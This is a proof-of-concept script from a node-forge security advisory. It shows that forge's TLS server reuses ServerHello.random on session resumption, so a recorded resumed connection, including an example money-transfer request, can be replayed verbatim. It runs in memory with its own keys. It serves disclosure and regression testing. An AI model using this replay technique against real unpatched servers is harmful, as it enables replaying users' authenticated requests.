// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-77vm-jqgc-x9wh
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/tls.js ("session cache").
//
// Run: node tests/pocs/ghsa-77vm-jqgc-x9wh.js

// TLS-R1 PoC: forge.tls server reuses ServerHello.random on session resumption ->
// a recorded resumed connection (incl. application data) replays verbatim.
// Own keys, in-memory transport only.
'use strict';
var forge = require('../..');
var pki = forge.pki;
console.log('node-forge version:', require('../../package.json').version);

function mkCert(cn, keys, issuer, issuerKey) {
  var c = pki.createCertificate();
  c.publicKey = keys.publicKey; c.serialNumber = '01';
  c.validity.notBefore = new Date(Date.now() - 86400000);
  c.validity.notAfter = new Date(Date.now() + 86400000);
  c.setSubject([{name: 'commonName', value: cn}]);
  c.setIssuer(issuer ? issuer.subject.attributes : [{name: 'commonName', value: cn}]);
  c.setExtensions([{name: 'basicConstraints', cA: !issuer}]);
  c.sign(issuerKey || keys.privateKey, forge.md.sha256.create());
  return pki.certificateFromPem(pki.certificateToPem(c)); // parsed form (store hash = DER-name SHA1)
}
var sk = pki.rsa.generateKeyPair(1024);
var scert = mkCert('server.test', sk);
var ck = pki.rsa.generateKeyPair(1024);
var ccert = mkCert('alice', ck);

var serverCache = forge.tls.createSessionCache();
var clientCache = forge.tls.createSessionCache();
var serverLog = [];

function newServer(tag, out) {
  return forge.tls.createConnection({
    server: true, sessionCache: serverCache, caStore: [ccert], verifyClient: process.env.VERIFY_CLIENT !== '0',
    getCertificate: function() { return pki.certificateToPem(scert); },
    getPrivateKey: function() { return pki.privateKeyToPem(sk.privateKey); },
    verify: function(c, v) { return v; },
    connected: function(c) {
      serverLog.push(tag + ': server connected, resuming=' + c.session.resuming +
        ' clientVerified=' + c.session.clientVerified);
    },
    tlsDataReady: function(c) { out(c.tlsData.getBytes()); },
    dataReady: function(c) {
      serverLog.push(tag + ': server received app data: ' + JSON.stringify(c.data.getBytes()));
    },
    closed: function() { serverLog.push(tag + ': server closed'); },
    error: function(c, e) { serverLog.push(tag + ': server error: ' + e.message); }
  });
}

function hsRandom(bytes) { // ServerHello.random from the server's first flight
  // record hdr 5, hs type 1, len 3, version 2 -> random at 11..43
  return forge.util.bytesToHex(bytes.substr(11, 32));
}

function runHonest(tag, msg) {
  var c2s = [], firstServerFlight = null, client, server;
  var q = [];
  server = newServer(tag, function(b) {
    if(firstServerFlight === null) firstServerFlight = b;
    q.push(function() { client.process(b); });
  });
  client = forge.tls.createConnection({
    server: false, sessionCache: clientCache, virtualHost: 'server.test', caStore: [scert],
    getCertificate: function() { return pki.certificateToPem(ccert); },
    getPrivateKey: function() { return pki.privateKeyToPem(ck.privateKey); },
    verify: function(c, v) { return v; },
    connected: function(c) { c.prepare(msg); c.close(); },
    tlsDataReady: function(c) { var b = c.tlsData.getBytes(); c2s.push(b); q.push(function() { server.process(b); }); },
    dataReady: function() {}, closed: function() {},
    error: function(c, e) { serverLog.push(tag + ': client error: ' + e.message); }
  });
  client.handshake();
  while(q.length) q.shift()();
  server.close();
  return {c2s: c2s, random: hsRandom(firstServerFlight)};
}

function replay(tag, c2s) {
  var firstServerFlight = null;
  var server = newServer(tag, function(b) { if(firstServerFlight === null) firstServerFlight = b; });
  c2s.forEach(function(b) { server.process(b); });
  server.close();
  return hsRandom(firstServerFlight);
}

var r1 = runHonest('conn1(full)', 'GET /login');
var r2 = runHonest('conn2(resumed)', 'POST /transfer?to=bob&amount=100');
var r3 = replay('conn3(ATTACKER replay of conn2)', r2.c2s);
var r4 = replay('conn4(ATTACKER replay of conn2)', r2.c2s);
serverLog.forEach(function(l) { console.log(l); });
console.log('ServerHello.random conn1 =', r1.random);
console.log('ServerHello.random conn2 =', r2.random);
console.log('ServerHello.random conn3 =', r3);
console.log('ServerHello.random conn4 =', r4);
console.log('RESULT: server_random reused on resumption:', r2.random === r3 && r1.random === r2.random);
